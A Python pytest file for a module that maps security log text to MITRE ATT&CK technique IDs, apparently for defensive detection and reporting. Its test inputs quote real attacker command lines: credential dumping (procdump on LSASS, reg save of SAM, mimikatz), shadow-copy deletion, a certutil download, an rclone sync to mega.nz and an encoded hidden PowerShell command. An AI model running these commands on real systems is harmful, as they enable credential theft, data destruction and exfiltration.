"""ATT&CK knowledge table and evidence-based technique mapping."""
import re

import pytest

from core.agent import attack

TACTICS = {"Reconnaissance", "Initial Access", "Execution", "Persistence", "Privilege Escalation", "Defense Evasion",
           "Credential Access", "Discovery", "Lateral Movement", "Collection", "Command and Control", "Exfiltration", "Impact"}


def _ids(text):
    return {m.id for m in attack.map_techniques(text)}


def test_table_integrity():
    assert len(attack.TECHNIQUES) >= 55
    for tid, (name, tactic) in attack.TECHNIQUES.items():
        assert re.fullmatch(r"T\d{4}(?:\.\d{3})?", tid), tid
        assert name and tactic in TACTICS, tid


def test_every_rule_points_at_a_known_technique():
    for pattern, ids in attack.RULES:
        assert isinstance(pattern, re.Pattern) and ids
        assert all(i in attack.TECHNIQUES for i in ids), ids


def test_normalise_and_allow_list():
    assert attack.normalise_id(" t1059.001 ") == "T1059.001"
    assert attack.normalise_id("T10599") is None and attack.normalise_id("") is None and attack.normalise_id("rm -rf") is None
    assert attack.is_known("t1486") and not attack.is_known("T9999") and not attack.is_known("T1059.999")


@pytest.mark.parametrize("text,expected", [
    ("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", {"T1059.001", "T1027"}),
    ("vssadmin delete shadows /all /quiet", {"T1490"}),
    ("wmic shadowcopy delete", {"T1490"}),
    ("3,400 files were encrypted with the .lockbit extension", {"T1486"}),
    ("Procdump.exe -ma lsass.exe lsass.dmp", {"T1003.001"}),
    ("rundll32.exe comsvcs.dll MiniDump 712 x.dmp full", {"T1003.001", "T1218.011"}),
    ("reg save hklm\\sam c:\\sam.hive", {"T1003.002"}),
    ("copy of ntds.dit created with ntdsutil", {"T1003.003"}),
    ("schtasks /create /tn Updater /tr c:\\x.exe", {"T1053.005"}),
    ("PSEXESVC service installed on SRV-APP-04", {"T1569.002", "T1021.002"}),
    ("240 failed logins for administrator", {"T1110"}),
    ("password spraying against 900 accounts", {"T1110.003"}),
    ("12 failed password attempts for root", {"T1110"}),
    ("invoice.docm attachment opened by the user", {"T1566.001", "T1204.002"}),
    ("wevtutil cl security executed", {"T1070.001"}),
    ("audit log cleared on DC01", {"T1070.001"}),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", {"T1562.001"}),
    ("certutil -urlcache -f http://x/a.exe a.exe", {"T1105"}),
    ("rclone sync to mega.nz", {"T1567"}),
    ("jndi:ldap://x/a exploit attempt", {"T1190"}),
    ("w3wp.exe spawned cmd.exe", {"T1190", "T1059.003"}),
    ("China Chopper web shell found", {"T1505.003"}),
    ("approved an MFA push after 20 denied pushes", {"T1621"}),
    ("launched 40 EC2 instances for crypto mining", {"T1496"}),
    ("Cobalt Strike beacon to 203.0.113.9", {"T1071.001"}),
    ("high entropy DNS TXT queries tunnel", {"T1071.004"}),
])
def test_rules_map_to_expected_techniques(text, expected):
    assert expected <= _ids(text), (text, _ids(text))


@pytest.mark.parametrize("text", [
    "Weekly patch summary: 98 percent of servers compliant.",
    "Windows Update installed KB5030211 on 200 workstations.",
    "The quarterly report.docx was updated by finance.",
    "User logged in successfully at 09:00.",
    "",
])
def test_ordinary_text_maps_to_nothing(text):
    assert attack.map_techniques(text) == []


def test_subtechnique_supersedes_parent():
    ids = _ids("phishing email with a macro-enabled invoice.xlsm attachment")
    assert "T1566.001" in ids and "T1566" not in ids


def test_every_mapping_carries_its_evidence():
    for m in attack.map_techniques("mimikatz sekurlsa::logonpasswords was run"):
        assert m.evidence and m.evidence.lower() in "mimikatz sekurlsa::logonpasswords was run".lower() and m.source == "rule"


def test_dns_name_containing_c2_is_not_c2_traffic():
    assert "T1071.001" not in _ids("queries to a.dnscat-c2.top and files named c2-notes.txt")
    assert "T1071.001" in _ids("c2 server contacted every 60 seconds")


def test_quarantine_does_not_imply_user_execution():
    """'ran' used to match inside 'quarantined'."""
    ids = _ids("gateway quarantined a message with an invoice.xlsm attachment")
    assert "T1566.001" in ids and "T1204.002" not in ids
